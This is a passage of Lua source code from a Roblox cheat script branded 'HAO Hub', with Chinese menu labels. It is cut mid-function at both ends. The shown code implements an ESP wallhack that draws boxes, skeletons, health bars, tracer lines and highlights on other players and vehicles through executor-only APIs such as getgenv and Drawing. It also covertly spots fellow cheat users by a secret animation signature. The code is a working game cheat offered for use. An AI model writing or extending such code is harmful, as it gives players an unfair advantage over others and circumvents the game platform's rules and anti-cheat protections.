        local charConn = player.CharacterAdded:Connect(function(newChar)
            task.wait(0.5)
            for i, tracker in pairs(espData.trackers) do
                if tracker.player == player then
                    if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                    if tracker.update then tracker.update:Disconnect() end
                    if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                    if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                    if tracker.destroyTracker then tracker.destroyTracker() end
                    table.remove(espData.trackers, i)
                    break
                end
            end
            if shouldShowESP(player) then createESP(player) end
        end)

        local ancestryConn = (model or player).AncestryChanged:Connect(function(_, parent)
            if parent == nil then
                task.wait(0.5)
                if shouldShowESP(player) then
                    for i, tracker in pairs(espData.trackers) do
                        if tracker.player == player then
                            if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                            if tracker.update then tracker.update:Disconnect() end
                            if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                            if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                            if tracker.destroyTracker then tracker.destroyTracker() end
                            table.remove(espData.trackers, i)
                            break
                        end
                    end
                    createESP(player)
                end
            end
        end)

        local teamConn = player:GetPropertyChangedSignal("Team"):Connect(function()
            if shouldShowESP(player) then
                for i, tracker in pairs(espData.trackers) do
                    if tracker.player == player then
                        if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                        if tracker.update then tracker.update:Disconnect() end
                        if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                        if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                        if tracker.destroyTracker then tracker.destroyTracker() end
                        table.remove(espData.trackers, i)
                        break
                    end
                end
                createESP(player)
            else
                removePlayerESP(player)
            end
        end)

        updateConnection = game:GetService("RunService").Heartbeat:Connect(updateDisplay)
        local tracker = {
            player = player, model = model, screenGui = screenGui, nameLabel = nameLabel, distLabel = distLabel,
            tracerLine = tracerLine, box = boxSquare, headDot = headDot, hpBarScreen = hpBarScreen,
            hpBarContainer = hpBarContainer, hpBarFill = hpBarFill, skeletonLines = skeletonLines, highlight = highlight,
            characterConnection = charConn, ancestryConnection = ancestryConn, teamConnection = teamConn,
            combatConn1 = combatConn1, combatConn2 = combatConn2, combatConn3 = combatConnConn3,
            update = updateConnection, destroyTracker = destroyTracker
        }
        updateDisplay()
        table.insert(espData.trackers, tracker)
        return tracker
    end

    local function removePlayerESP(player)
        for i, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                if tracker.update then tracker.update:Disconnect() end
                if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                if tracker.destroyTracker then tracker.destroyTracker() end
                table.remove(espData.trackers, i)
                break
            end
        end
    end

    local function refreshAllESP()
        local localPlayer = game.Players.LocalPlayer
        for _, player in pairs(game.Players:GetPlayers()) do
            if player ~= localPlayer then
                if shouldShowESP(player) then createESP(player) else removePlayerESP(player) end
            end
        end
    end

    local function startPeriodicCheck()
        local checkConn = game:GetService("RunService").Heartbeat:Connect(function()
            if not playerESPEnabled then return end
            local localPlayer = game.Players.LocalPlayer
            for _, player in pairs(game.Players:GetPlayers()) do
                if player ~= localPlayer then
                    local hasESP = false
                    for _, tracker in pairs(espData.trackers) do
                        if tracker.player == player then hasESP = true; break end
                    end
                    if shouldShowESP(player) and not hasESP then createESP(player)
                    elseif not shouldShowESP(player) and hasESP then removePlayerESP(player) end
                end
            end
        end)
        table.insert(espData.connections, checkConn)
    end

    local function monitorPlayers()
        local localPlayer = game.Players.LocalPlayer
        refreshAllESP()
        startPeriodicCheck()
        local addConn = game.Players.PlayerAdded:Connect(function(player)
            if player ~= localPlayer then
                task.wait(1)
                if shouldShowESP(player) then createESP(player) end
            end
        end)
        table.insert(espData.connections, addConn)
        local removeConn = game.Players.PlayerRemoving:Connect(function(player)
            removePlayerESP(player)
        end)
        table.insert(espData.connections, removeConn)
    end

    ET:Toggle({
        Title = "玩家透视总开关",
        Default = false,
        Callback = function(Value)
            playerESPEnabled = Value
            if Value then
                cleanESP()
                monitorPlayers()
            else
                cleanESP()
            end
        end
    })
    ET:Toggle({
        Title = "显示名字",
        Default = false,
        Callback = function(Value)
            espElements.name = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.nameLabel then tracker.nameLabel.Visible = Value end
            end
        end
    })
    ET:Toggle({
        Title = "显示距离",
        Default = false,
        Callback = function(Value)
            espElements.distance = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.distLabel then tracker.distLabel.Visible = (Value or espElements.health) end
            end
        end
    })
    ET:Toggle({
        Title = "显示血量",
        Default = false,
        Callback = function(Value)
            espElements.health = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.distLabel then tracker.distLabel.Visible = (espElements.distance or Value) end
            end
        end
    })
    ET:Toggle({
        Title = "显示高亮",
        Default = false,
        Callback = function(Value)
            espElements.highlight = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.highlight then tracker.highlight.Enabled = Value and tracker.model ~= nil end
            end
        end
    })
    ET:Toggle({
        Title = "显示方框",
        Default = false,
        Callback = function(Value)
            espElements.box = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.box then tracker.box.Visible = Value end
            end
        end
    })
    ET:Toggle({
        Title = "显示头部圆点",
        Default = false,
        Callback = function(Value)
            espElements.headDot = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.headDot then tracker.headDot.Visible = Value end
            end
        end
    })
    ET:Toggle({
        Title = "显示骨骼",
        Default = false,
        Callback = function(Value)
            espElements.skeleton = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.skeletonLines then for _, line in ipairs(tracker.skeletonLines) do line.Visible = Value end end
            end
        end
    })
    ET:Toggle({
        Title = "显示方框边血条",
        Default = false,
        Callback = function(Value)
            espElements.hpBar = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.hpBarContainer then tracker.hpBarContainer.Visible = Value end
            end
        end
    })
    ET:Toggle({
        Title = "显示追踪线",
        Default = false,
        Callback = function(Value) espElements.tracer = Value end
    })

    ET:Toggle({
        Title = "活体检测",
        Default = false,
        Callback = function(Value)
            espElements.aliveCheck = Value
            if playerESPEnabled then refreshAllESP() end
        end
    })

    ET:Toggle({
        Title = "墙壁检测",
        Default = false,
        Callback = function(Value)
            espElements.wallCheck = Value
            if playerESPEnabled then refreshAllESP() end
        end
    })

    ET:Toggle({
        Title = "好友检测",
        Default = false,
        Callback = function(Value)
            espElements.friendCheck = Value
            if playerESPEnabled then refreshAllESP() end
        end
    })

    ET:Dropdown({
        Title = "追踪线起点", Values = {"屏幕底部", "屏幕中心", "屏幕顶部", "头部"}, Value = "屏幕底部",
        Callback = function(Value) tracerOrigin = Value end
    })
    ET:Dropdown({
        Title = "名称显示位置", Values = {"上方", "中间"}, Value = "上方",
        Callback = function(Value) textPosition = Value end
    })

    local dropdownValues = {"逃犯"}
    for _, teamName in ipairs(allTeamNames) do table.insert(dropdownValues, teamChineseNames[teamName]) end
    local defaultSelectedValues = {"逃犯"}
    for _, teamName in ipairs(allTeamNames) do table.insert(defaultSelectedValues, teamChineseNames[teamName]) end

    ET:Dropdown({
        Title = "选择透视队伍",
        Values = dropdownValues,
        Value = defaultSelectedValues,
        Multi = true,
        AllowNone = true,
        Callback = function(options)
            for teamName, _ in pairs(selectedTeams) do selectedTeams[teamName] = false end
            showFugitive = false
            for _, option in ipairs(options) do
                if option == "逃犯" then showFugitive = true
                else
                    for eng, chn in pairs(teamChineseNames) do
                        if chn == option then selectedTeams[eng] = true; break end
                    end
                end
            end
            for _, tracker in pairs(espData.trackers) do updateESPDisplay(tracker.player) end
            if playerESPEnabled then refreshAllESP() end
        end
    })
end)

    ET:Divider({ Title = "" })

local run = function(func) func() end

run(function()
    _G.PiESPConfig = {
        enabled = false,
        animationId = "rbxassetid://507770239",
        scanInterval = 1,
        animSpeed = 0.0118,
        espData = {
            trackers = {},
            connections = {},
            playersToTrack = {}
        }
    }
end)

run(function()
    _G.PiESPServices = {
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        CoreGui = game:GetService("CoreGui"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    local Players = _G.PiESPServices.Players
    local RunService = _G.PiESPServices.RunService
    local CoreGui = _G.PiESPServices.CoreGui
    local LocalPlayer = _G.PiESPServices.LocalPlayer
    local config = _G.PiESPConfig
    local espData = config.espData

    local espEnabled = false

    genv = getgenv()
    genv.PiScriptUsers = genv.PiScriptUsers or {}

    local ANIMATION_ID = config.animationId
    local ANIM_SPEED = config.animSpeed

    local function cleanESP()
        for _, tracker in pairs(espData.trackers) do
            if tracker.screenGui then tracker.screenGui:Destroy() end
            if tracker.highlight then tracker.highlight:Destroy() end
            if tracker.heartbeat then tracker.heartbeat:Disconnect() end
        end

        for _, conn in pairs(espData.connections) do
            if conn then conn:Disconnect() end
        end

        espData.trackers = {}
        espData.connections = {}
        espData.playersToTrack = {}
    end

    local function getRootPart(character)
        return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChildWhichIsA("BasePart"))
    end

    local function getPlrPos(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local part = ch:FindFirstChild("HumanoidRootPart")
                or ch:FindFirstChild("UpperTorso")
                or ch:FindFirstChild("Torso")
                or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then
                return part.Position
            end
        end
        local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" then
            return ap
        end
        return nil
    end

    local function getHealth(character)
        local humanoid = character and character:FindFirstChildWhichIsA("Humanoid")
        if humanoid and humanoid.Health > 0 then
            return math.floor(humanoid.Health)
        end
        return 0
    end

    local function isPlayingSecretAnimation(character)
        if not character or not character.Parent then return false end

        local humanoid = character:FindFirstChildOfClass("Humanoid")
        local animator = humanoid and humanoid:FindFirstChildOfClass("Animator")
        if not animator then return false end

        local ok, tracks = pcall(function()
            return animator:GetPlayingAnimationTracks()
        end)
        if not ok or not tracks then return false end

        for _, track in ipairs(tracks) do
            local anim = track.Animation
            if anim and anim.AnimationId == ANIMATION_ID then
                local speed = track.Speed
                if speed > 0.0117 and speed < 0.0119 then
                    return true
                end
            end
        end
        return false
    end

    local function createESP(player)
        if player == LocalPlayer then return end
        if not espEnabled then return end
        if not table.find(genv.PiScriptUsers, player.UserId) then return end

        for _, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                return tracker
            end
        end

        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "PiScriptESP_Text"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        screenGui.Parent = CoreGui

        local textContainer = Instance.new("Frame")
        textContainer.Name = "TextContainer"
        textContainer.BackgroundTransparency = 1
        textContainer.Size = UDim2.new(0, 220, 0, 38)
        textContainer.Position = UDim2.new(0, -9999, 0, -9999)
        textContainer.Visible = false
        textContainer.Parent = screenGui

        local nameLabel = Instance.new("TextLabel")
        nameLabel.Name = "NameLabel"
        nameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        nameLabel.Position = UDim2.new(0, 0, 0, 0)
        nameLabel.BackgroundTransparency = 1
        nameLabel.TextColor3 = Color3.new(1, 1, 1)
        nameLabel.TextSize = 14
        nameLabel.Font = Enum.Font.SourceSansBold
        nameLabel.Text = "HAO Hub用户[" .. player.Name .. "]"
        nameLabel.TextYAlignment = Enum.TextYAlignment.Bottom
        nameLabel.TextStrokeTransparency = 0.4
        nameLabel.TextStrokeColor3 = Color3.new(0, 0, 0)
        nameLabel.Parent = textContainer

        local infoLabel = Instance.new("TextLabel")
        infoLabel.Name = "InfoLabel"
        infoLabel.Size = UDim2.new(1, 0, 0.5, 0)
        infoLabel.Position = UDim2.new(0, 0, 0.5, 0)
        infoLabel.BackgroundTransparency = 1
        infoLabel.TextColor3 = Color3.new(1, 1, 1)
        infoLabel.TextSize = 12
        infoLabel.Font = Enum.Font.SourceSans
        infoLabel.Text = "[0/0]"
        infoLabel.TextYAlignment = Enum.TextYAlignment.Top
        infoLabel.TextStrokeTransparency = 0.4
        infoLabel.TextStrokeColor3 = Color3.new(0, 0, 0)
        infoLabel.Parent = textContainer

        local highlight = Instance.new("Highlight")
        highlight.Name = "PiScriptESP_Highlight"
        highlight.FillColor = Color3.new(1, 1, 1)
        highlight.FillTransparency = 0.5
        highlight.OutlineColor = Color3.new(1, 1, 1)
        highlight.OutlineTransparency = 0.2
        highlight.Parent = CoreGui

        local function updateDisplay()
            if not espEnabled then
                if textContainer then textContainer.Visible = false end
                if highlight then highlight.Enabled = false end
                return
            end

            local curChar = player.Character
            local targetPos = getPlrPos(player)
            if not targetPos then
                if textContainer then textContainer.Visible = false end
                if highlight then highlight.Enabled = false end
                return
            end

            local cam = workspace.CurrentCamera
            if not cam then
                if textContainer then textContainer.Visible = false end
                if highlight then highlight.Enabled = false end
                return
            end

            local localRootNow = getRootPart(LocalPlayer.Character)
        local distNow = 0
        if localRootNow then
            distNow = math.floor((localRootNow.Position - targetPos).Magnitude)
        end
        if distNow > 1000 then
            if textContainer then textContainer.Visible = false end
            if highlight then highlight.Enabled = false end
            return
        end

        local screenPos, onScreen = cam:WorldToViewportPoint(targetPos)

        if highlight then
                if curChar and curChar.Parent then
                    if highlight.Adornee ~= curChar then
                        highlight.Adornee = curChar
                    end
                    highlight.Enabled = true
                else
                    highlight.Enabled = false
                end
            end

            if not onScreen then
                if textContainer then textContainer.Visible = false end
                return
            end

            local nameTxt = "HAO Hub用户[" .. player.Name .. "]"
        if nameLabel.Text ~= nameTxt then nameLabel.Text = nameTxt end
        local health = getHealth(curChar)
        local infoTxt = string.format("[%d/%d]", distNow, health)
        if infoLabel.Text ~= infoTxt then infoLabel.Text = infoTxt end

            if textContainer then
                textContainer.Visible = true
                local textWidth  = 220
                local textHeight = 38
                textContainer.Position = UDim2.new(
                    0, screenPos.X - textWidth / 2,
                    0, screenPos.Y - textHeight / 2
                )
                textContainer.Size = UDim2.new(0, textWidth, 0, textHeight)
            end
        end

        local tracker = {
            player = player,
            screenGui = screenGui,
            textContainer = textContainer,
            nameLabel = nameLabel,
            infoLabel = infoLabel,
            highlight = highlight,
            heartbeat = (function()
                local tk = 0
                return RunService.Heartbeat:Connect(function()
                    tk = tk + 1
                    if tk % 3 ~= 0 then return end
                    updateDisplay()
                end)
            end)()
        }

        updateDisplay()
        table.insert(espData.trackers, tracker)
        return tracker
    end

    local function removeESP(player)
        for i = #espData.trackers, 1, -1 do
            local tracker = espData.trackers[i]
            if tracker.player == player then
                if tracker.screenGui then tracker.screenGui:Destroy() end
                if tracker.highlight then tracker.highlight:Destroy() end
                if tracker.heartbeat then tracker.heartbeat:Disconnect() end
                table.remove(espData.trackers, i)
            end
        end
    end

    local function hasTracker(player)
        for _, t in pairs(espData.trackers) do
            if t.player == player then return true end
        end
        return false
    end

    local function refreshAllESP()
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer and table.find(genv.PiScriptUsers, player.UserId) then
                if not hasTracker(player) then
                    createESP(player)
                end
            end
        end
    end

    local function scanAndAddUsers()
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                local character = player.Character

                if character and character.Parent and isPlayingSecretAnimation(character) then
                    if not table.find(genv.PiScriptUsers, player.UserId) then
                        table.insert(genv.PiScriptUsers, player.UserId)
                    end
                end

                if table.find(genv.PiScriptUsers, player.UserId) then
                    if espEnabled and not hasTracker(player) then
                        createESP(player)
                    end
                end
            end
        end
    end

    local function monitorPlayers()
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                local charConn = player.CharacterAdded:Connect(function(character)
                    task.wait(0.5)
                    if table.find(genv.PiScriptUsers, player.UserId) and espEnabled then
                        if not hasTracker(player) then
                            createESP(player)
                        end
                    end
                end)
                table.insert(espData.connections, charConn)

                if player.Character and table.find(genv.PiScriptUsers, player.UserId) then
                    if not hasTracker(player) then
                        createESP(player)
                    end
                end
            end
        end

        local playerConn = Players.PlayerAdded:Connect(function(player)
            if player == LocalPlayer then return end

            local charConn = player.CharacterAdded:Connect(function(character)
                task.wait(0.5)
                if table.find(genv.PiScriptUsers, player.UserId) and espEnabled then
                    if not hasTracker(player) then
                        createESP(player)
                    end
                end
            end)
            table.insert(espData.connections, charConn)

            if player.Character and table.find(genv.PiScriptUsers, player.UserId) then
                if not hasTracker(player) then
                    createESP(player)
                end
            end
        end)
        table.insert(espData.connections, playerConn)

        local leaveConn = Players.PlayerRemoving:Connect(function(player)
            removeESP(player)
        end)
        table.insert(espData.connections, leaveConn)

        local scanAccum = 0
        local scanConn = RunService.Heartbeat:Connect(function(dt)
            if not espEnabled then return end
            scanAccum = scanAccum + dt
            if scanAccum >= config.scanInterval then
                scanAccum = 0
                scanAndAddUsers()
            end
        end)
        table.insert(espData.connections, scanConn)
    end

    _G.PiESPModule = {
        enable = function()
            espEnabled = true
            config.enabled = true
            cleanESP()
            monitorPlayers()
            scanAndAddUsers()
            refreshAllESP()
            task.delay(config.scanInterval, function()
                if espEnabled then scanAndAddUsers() end
            end)
            task.delay(config.scanInterval * 3, function()
                if espEnabled then scanAndAddUsers() end
            end)
        end,
        disable = function()
            espEnabled = false
            config.enabled = false
            cleanESP()
            genv.PiScriptUsers = {}
        end,
        isEnabled = function()
            return espEnabled
        end
    }
end)

run(function()
    local module = _G.PiESPModule

    ET:Toggle({
        Title = "HAO Hub用户透视",
        Default = false,
        Callback = function(state)
            if state then
                module.enable()
            else
                module.disable()
            end
        end
    })
end)

ET:Divider({ Title = "" })

local run = function(func) func() end

run(function()
    local vehicleESPEnabled = false
    local espData = { trackers = {}, connections = {} }

    local VEHICLE_COLOR = Color3.fromRGB(0, 0, 0)
    local STROKE_COLOR = Color3.fromRGB(255, 255, 255)

    local vehicleElements = {
        name = true,
        distance = true,
        highlight = true,
        box = true,
        tracer = true
    }

    local textPosition = "中间"
    local tracerOrigin = "屏幕底部"

    local function cleanESP()
        for _, tracker in pairs(espData.trackers) do
            if tracker.screenGui then tracker.screenGui:Destroy() end
            if tracker.highlight then tracker.highlight:Destroy() end
            if tracker.box then tracker.box:Remove() end
            if tracker.tracerLine then tracker.tracerLine:Remove() end
            if tracker.update then tracker.update:Disconnect() end
            if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
        end
        for _, conn in pairs(espData.connections) do
            if conn then conn:Disconnect() end
        end
        espData.trackers = {}
        espData.connections = {}
    end

    local function getRootPart(character)
        return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChildWhichIsA("BasePart"))
    end

    local function getVehiclePos(vehicle)
        if not vehicle then return nil end

        local ap = vehicle:GetAttribute("CharacterPosition") or vehicle:GetAttribute("DelayedCharacterPosition") or vehicle:GetAttribute("Position")
        if ap and typeof(ap) == "Vector3" and ap.Magnitude > 1 then
            return ap
        end

        local part = vehicle.PrimaryPart 
            or vehicle:FindFirstChild("HumanoidRootPart") 
            or vehicle:FindFirstChildWhichIsA("BasePart")
        if part and part.Position.Magnitude > 1 then
            return part.Position
        end

        local ok, pivot = pcall(function()
            return vehicle:GetPivot()
        end)
        if ok and pivot and pivot.Position.Magnitude > 1 then
            return pivot.Position
        end

        return nil
    end

    local function getVehicleName(vehicle)
        local displayName = vehicle:GetAttribute("DisplayName") or vehicle:GetAttribute("Name")
        if displayName then return displayName end
        return vehicle.Name
    end

    local function createESP(vehicle)
        if not vehicleESPEnabled or not vehicle:IsA("Model") then return end

        for i, tracker in pairs(espData.trackers) do
            if tracker.vehicle == vehicle then
                if tracker.screenGui then tracker.screenGui:Destroy() end
                if tracker.highlight then tracker.highlight:Destroy() end
                if tracker.box then tracker.box:Remove() end
                if tracker.tracerLine then tracker.tracerLine:Remove() end
                if tracker.update then tracker.update:Disconnect() end
                if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                table.remove(espData.trackers, i)
                break
            end
        end

        local targetPos = getVehiclePos(vehicle)
        if not targetPos then return end

        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "VehicleESP_Text"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        screenGui.Parent = game.CoreGui

        local textContainer = Instance.new("Frame")
        textContainer.Name = "TextContainer"
        textContainer.BackgroundTransparency = 1
        textContainer.Size = UDim2.new(0, 220, 0, 40)
        textContainer.Position = UDim2.new(0, -9999, 0, -9999)
        textContainer.Visible = false
        textContainer.Parent = screenGui

        local nameLabel = Instance.new("TextLabel")
        nameLabel.Name = "NameLabel"
        nameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        nameLabel.Position = UDim2.new(0, 0, 0, 0)
        nameLabel.BackgroundTransparency = 1
        nameLabel.TextColor3 = VEHICLE_COLOR
        nameLabel.TextSize = 14
        nameLabel.Font = Enum.Font.SourceSansBold
        nameLabel.Text = "[车辆] " .. getVehicleName(vehicle)
        nameLabel.TextYAlignment = Enum.TextYAlignment.Bottom
        nameLabel.TextStrokeTransparency = 0
        nameLabel.TextStrokeColor3 = STROKE_COLOR
        nameLabel.Visible = vehicleElements.name
        nameLabel.Parent = textContainer

        local distLabel = Instance.new("TextLabel")
        distLabel.Name = "DistLabel"
        distLabel.Size = UDim2.new(1, 0, 0.5, 0)
        distLabel.Position = UDim2.new(0, 0, 0.5, 0)
        distLabel.BackgroundTransparency = 1
        distLabel.TextColor3 = VEHICLE_COLOR
        distLabel.TextSize = 12
        distLabel.Font = Enum.Font.SourceSans
        distLabel.TextYAlignment = Enum.TextYAlignment.Top
        distLabel.TextStrokeTransparency = 0
        distLabel.TextStrokeColor3 = STROKE_COLOR
        distLabel.Visible = vehicleElements.distance
        distLabel.Parent = textContainer

        local highlight = Instance.new("Highlight")
        highlight.Name = "VehicleESP_Highlight"
        highlight.Adornee = vehicle
        highlight.Enabled = vehicleElements.highlight
        highlight.FillColor = VEHICLE_COLOR
        highlight.FillTransparency = 0.75
        highlight.OutlineColor = VEHICLE_COLOR
        highlight.OutlineTransparency = 0
        highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        highlight.Parent = game.CoreGui

        local boxSquare = Drawing.new("Square")
        boxSquare.Thickness = 1
        boxSquare.Color = VEHICLE_COLOR
        boxSquare.Filled = false
        boxSquare.Transparency = 1
        boxSquare.Visible = false

        local tracerLine = Drawing.new("Line")
        tracerLine.Thickness = 1
        tracerLine.Color = VEHICLE_COLOR
        tracerLine.Transparency = 0.5
        tracerLine.Visible = false

        local updateConnection

        local function hideAll()
            if boxSquare then boxSquare.Visible = false end
            if textContainer then textContainer.Visible = false end
            if tracerLine then tracerLine.Visible = false end
        end

        local function updateDisplay()
            if not vehicleESPEnabled or not vehicle.Parent then
                hideAll()
                return
            end

            local cam = workspace.CurrentCamera
            if not cam then hideAll(); return end

            local localPlayer = game.Players.LocalPlayer
            local myChr = localPlayer.Character
            local myRoot = getRootPart(myChr)

            local targetPos = getVehiclePos(vehicle)
            if not targetPos then hideAll(); return end

            local hasPhysicalModel = vehicle.PrimaryPart or vehicle:FindFirstChildWhichIsA("BasePart")
            local screenPos, onScreen = cam:WorldToViewportPoint(targetPos)

            if not onScreen then
                hideAll()
                return
            end

            if nameLabel then
                nameLabel.Text = "[车辆] " .. getVehicleName(vehicle)
                nameLabel.Visible = vehicleElements.name
            end

            if distLabel then
                local dist = (myRoot and targetPos) and (myRoot.Position - targetPos).Magnitude or 0
                distLabel.Text = string.format("[%.1f]", dist)
                distLabel.Visible = vehicleElements.distance
            end

            local boxPosX, boxPosY, boxW, boxH = nil, nil, nil, nil

            if hasPhysicalModel then
                local cf, size = vehicle:GetBoundingBox()
                local corners = {
                    cf * CFrame.new(size.X/2, size.Y/2, size.Z/2), cf * CFrame.new(-size.X/2, size.Y/2, size.Z/2),
                    cf * CFrame.new(size.X/2, size.Y/2, -size.Z/2), cf * CFrame.new(-size.X/2, size.Y/2, -size.Z/2),
                    cf * CFrame.new(size.X/2, -size.Y/2, size.Z/2), cf * CFrame.new(-size.X/2, -size.Y/2, size.Z/2),
                    cf * CFrame.new(size.X/2, -size.Y/2, -size.Z/2), cf * CFrame.new(-size.X/2, -size.Y/2, -size.Z/2)
                }
                local minX, minY, maxX, maxY = math.huge, math.huge, -math.huge, -math.huge
                local onScreenCount = 0
                for _, c in ipairs(corners) do
                    local sPos, onScr = cam:WorldToViewportPoint(c.Position)
                    if onScr then
                        onScreenCount = onScreenCount + 1
                        minX = math.min(minX, sPos.X)
                        maxX = math.max(maxX, sPos.X)
                        minY = math.min(minY, sPos.Y)
                        maxY = math.max(maxY, sPos.Y)
                    end
                end
                if onScreenCount > 0 then
                    boxPosX, boxPosY = minX, minY
                    boxW, boxH = maxX - minX, maxY - minY
                end
            end

            if not boxPosX then
                boxW = 50
                boxH = 50
                boxPosX = screenPos.X - boxW / 2
                boxPosY = screenPos.Y - boxH / 2
            end

            if textContainer then
                textContainer.Visible = true
                local textWidth  = 220
                local textHeight = 38
                local textX = boxPosX + boxW / 2 - textWidth / 2
                local textY
                if textPosition == "上方" then
                    textY = boxPosY - textHeight
                else
                    textY = boxPosY + boxH / 2 - textHeight / 2
                end
                textContainer.Position = UDim2.new(0, textX, 0, textY)
                textContainer.Size = UDim2.new(0, textWidth, 0, textHeight)
            end

            if vehicleElements.tracer and tracerLine then
                tracerLine.Visible = true
                local vp = cam.ViewportSize
                if tracerOrigin == "屏幕中心" then
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y / 2)
                elseif tracerOrigin == "屏幕顶部" then
                    tracerLine.From = Vector2.new(vp.X / 2, 0)
                else
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y)
                end
                tracerLine.To = Vector2.new(screenPos.X, screenPos.Y)
            elseif tracerLine then
                tracerLine.Visible = false
            end

            if vehicleElements.box and boxSquare then
                boxSquare.Size     = Vector2.new(boxW, boxH)
                boxSquare.Position = Vector2.new(boxPosX, boxPosY)
                boxSquare.Visible  = true
            elseif boxSquare then
                boxSquare.Visible = false
            end

            if highlight then
                highlight.Enabled = vehicleElements.highlight and (hasPhysicalModel ~= nil)
            end
        end

        local ancestryConn = vehicle.AncestryChanged:Connect(function(_, parent)
            if parent == nil then
                task.wait(0.5)
                for i, tracker in pairs(espData.trackers) do
                    if tracker.vehicle == vehicle then
                        if tracker.screenGui then tracker.screenGui:Destroy() end
                        if tracker.highlight then tracker.highlight:Destroy() end
                        if tracker.box then tracker.box:Remove() end
                        if tracker.tracerLine then tracker.tracerLine:Remove() end
                        if tracker.update then tracker.update:Disconnect() end
                        if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                        table.remove(espData.trackers, i)
                        break
                    end
                end
            end
        end)

        updateConnection = game:GetService("RunService").Heartbeat:Connect(updateDisplay)
        local tracker = {
            vehicle = vehicle,
            screenGui = screenGui,
            nameLabel = nameLabel,
            distLabel = distLabel,
            box = boxSquare,
            tracerLine = tracerLine,
            highlight = highlight,
            update = updateConnection,
            ancestryConnection = ancestryConn
        }
        updateDisplay()
        table.insert(espData.trackers, tracker)
        return tracker
    end

    local function refreshAllESP()
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return end
        local vehicles = gameplay:FindFirstChild("Vehicles")
        if not vehicles then return end

        for _, vehicle in ipairs(vehicles:GetChildren()) do
            if vehicle:IsA("Model") then
                local hasESP = false
                for _, tracker in pairs(espData.trackers) do
                    if tracker.vehicle == vehicle then hasESP = true; break end
                end
                if not hasESP then createESP(vehicle) end
            end
        end
    end

    local function startPeriodicCheck()
        local checkConn = game:GetService("RunService").Heartbeat:Connect(function()
            if not vehicleESPEnabled then return end
            refreshAllESP()
        end)
        table.insert(espData.connections, checkConn)
    end

    local function monitorVehicles()
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return end
        local vehicles = gameplay:FindFirstChild("Vehicles")
        if not vehicles then return end

        refreshAllESP()
        startPeriodicCheck()

        local addConn = vehicles.ChildAdded:Connect(function(child)
            if vehicleESPEnabled and child:IsA("Model") then
                task.wait(0.5)
                createESP(child)
            end
        end)
        table.insert(espData.connections, addConn)
    end

    ET:Toggle({
        Title = "车辆透视总开关",
        Default = false,
        Callback = function(Value)
            vehicleESPEnabled = Value
            if Value then
                cleanESP()
                monitorVehicles()
            else
                cleanESP()
            end
        end
    })

    ET:Toggle({
        Title = "显示车辆名称",
        Default = true,
        Callback = function(Value)
            vehicleElements.name = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.nameLabel then tracker.nameLabel.Visible = Value end
            end
        end
    })

    ET:Toggle({
        Title = "显示车辆距离",
        Default = true,
        Callback = function(Value)
            vehicleElements.distance = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.distLabel then tracker.distLabel.Visible = Value end
            end
        end
    })

    ET:Toggle({
        Title = "显示车辆高亮",
        Default = true,
        Callback = function(Value)
            vehicleElements.highlight = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.highlight then tracker.highlight.Enabled = Value and tracker.vehicle ~= nil end
            end
        end
    })

    ET:Toggle({
        Title = "显示车辆方框",
        Default = true,
        Callback = function(Value)
            vehicleElements.box = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.box then tracker.box.Visible = Value end
            end
        end
    })

    ET:Toggle({
        Title = "显示车辆追踪线",
        Default = true,
        Callback = function(Value)
            vehicleElements.tracer = Value
            for _, tracker in pairs(espData.trackers) do
                if not Value and tracker.tracerLine then tracker.tracerLine.Visible = false end
            end
        end
    })

    ET:Dropdown({
        Title = "车辆名称显示位置", 
        Values = {"上方", "中间"}, 
        Value = "中间",
